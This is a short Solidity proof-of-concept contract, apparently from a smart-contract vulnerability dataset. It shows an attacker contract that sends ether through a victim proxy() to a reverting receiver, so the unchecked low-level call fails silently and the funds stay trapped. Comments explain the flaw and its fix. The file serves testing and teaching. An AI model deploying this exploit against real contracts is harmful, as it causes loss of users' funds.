pragma solidity ^0.4.24;
import "../dataset/unchecked_low_level_calls/0xb11b2fed6c9354f7aa2f658d3b4d7b31d8a13b77.sol";

// Proof-of-concept attacker for the unchecked low-level call in Proxy.proxy().
// The attacker routes ether through the victim's proxy() to a recipient (itself)
// whose fallback reverts. Because proxy() never checks the return value of the
// low-level call, the inner transfer silently fails while proxy() still succeeds,
// causing the forwarded ether to be lost / trapped in the victim instead of being
// delivered. A correct fix (require(target.call...)) makes proxy() revert here.
contract Attack {
    DepositProxy public victim;

    constructor(address _victim) public {
        victim = DepositProxy(_victim);
    }

    // Trigger the vulnerable unchecked call. Forwarded value is directed back to
    // this contract whose fallback reverts -> inner call fails but is ignored.
    function pwn() public payable {
        victim.proxy.value(msg.value)(address(this), "");
    }

    // Reverting receiver: makes the inner low-level call fail.
    function () public payable {
        revert("reject");
    }
}
